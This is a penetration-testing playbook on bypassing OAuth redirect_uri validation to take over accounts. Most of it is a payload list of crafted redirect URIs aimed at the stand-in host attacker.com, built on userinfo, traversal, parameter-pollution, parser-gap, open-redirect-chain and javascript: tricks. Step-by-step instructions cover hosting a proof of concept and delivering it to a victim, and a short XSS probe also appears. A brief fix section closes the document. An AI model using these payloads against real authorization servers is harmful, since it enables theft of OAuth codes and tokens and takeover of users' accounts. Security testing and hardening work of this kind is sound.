# OAuth `redirect_uri` bypass → account takeover

> Deep playbook. Sources: HackTricks (oauth-to-account-takeover), PayloadsAllTheThings,
> PortSwigger Academy, RFC 9700 §4.1, real CVEs (2026-25649 Traccar, 2026-32235 Backstage,
> 2026-3872 Keycloak wildcard). Janus module: `redirect_uri` (active authority-verified bypass + HPP probes).

## What
The authorization server redirects the code/token to `redirect_uri`. If validation is
loose, an attacker points it at a host/page they control and steals the `code` (code flow)
or `access_token` (implicit, in the `#fragment`) → full ATO.

## Where to look
- `GET /authorize?...&redirect_uri=...` on the OAuth server.
- Also validate these sibling params (same bypass class): `client_uri`, `logo_uri`,
  `policy_uri`, `tos_uri`, `initiate_login_uri`, `request_uri`, `sector_identifier_uri`,
  `jwks_uri` (last two → SSRF, see oidc-ssrf).

## Methodology (step by step)
1. Capture a normal flow; note the registered `redirect_uri` and whether validation is
   exact-match, prefix, substring, or regex.
2. Try each payload below; watch the `Location` header / where the code|token lands.
3. If the server reflects/redirects off-domain → craft a PoC that captures the fragment
   (implicit) or exchanges the code (code flow), host on the exploit server, deliver to victim.
4. For implicit, chain with an on-domain **proxy page** that leaks `location.hash` via
   `postMessage` (see oauth-token-theft).

## Payloads / techniques (full)
```
# fully different host
https://attacker.com
# substring / suffix confusion (weak "startswith"/"contains")
https://legit.com.attacker.com
https://attacker.com/legit.com
https://attacker.com#legit.com
https://attacker.com?legit.com
https://attacker.com%2f.legit.com
# @ userinfo trick (host is after @)
https://legit.com@attacker.com
https://attacker.com\@legit.com
# path traversal (no normalization)
https://legit.com/callback/../../attacker
https://legit.com/oauth/%2e%2e/%2e%2e/attacker
https://legit.com/redirect/..%2f..%2fattacker
# parameter pollution (two redirect_uri)
redirect_uri=https://legit.com/callback&redirect_uri=https://attacker.com
# backslash / browser-vs-server parser gap
https://attacker.com\.legit.com
https://legit.com\.attacker.com
https://attacker.com/\/legit.com
# localhost / loopback allowances
http://localhost.attacker.com   http://127.0.0.1.attacker.com
# wildcard subdomain abuse -> claim dangling DNS / S3 / unclaimed subdomain
https://unclaimed-sub.legit.com   (then host your callback there)
# open redirect CHAIN on an allowed host (most common real-world)
redirect_uri=https://legit.com/redirect?url=https://attacker.com
redirect_uri=https://legit.com/out?next=//attacker.com
# scheme / data tricks
redirect_uri=//attacker.com      data:text/html,...      javascript:...
```

## Confirming signals
- `302` with `Location` toward the attacker host, OR code/token delivered off-domain.
- `invalid_redirect_uri` / `redirect_uri_mismatch` = properly validated (good).
- Partial/substring match accepted, or query/fragment ignored during comparison = vulnerable.

## Real variants
- **Keycloak wildcard** (CVE-2026-3872): `*` in registered URI over-matches.
- **Open-redirect chain**: redirect_uri is exact-match valid but points to an on-site open
  redirect that forwards the code — the #1 real-world finding.
- **Reflected XSS in callback**: `redirectUrl=...</script><h1>test</h1>` echoed post-login.

## Tools
Burp Repeater + **OAUTHScan**; Janus `redirect_uri` (12 payloads). For open-redirect
hunting on allowed hosts: `oralyzer`, Burp.

## Fix
Exact-match against a pre-registered allowlist; no wildcards; validate the full URI
(scheme+host+path), ignore nothing.
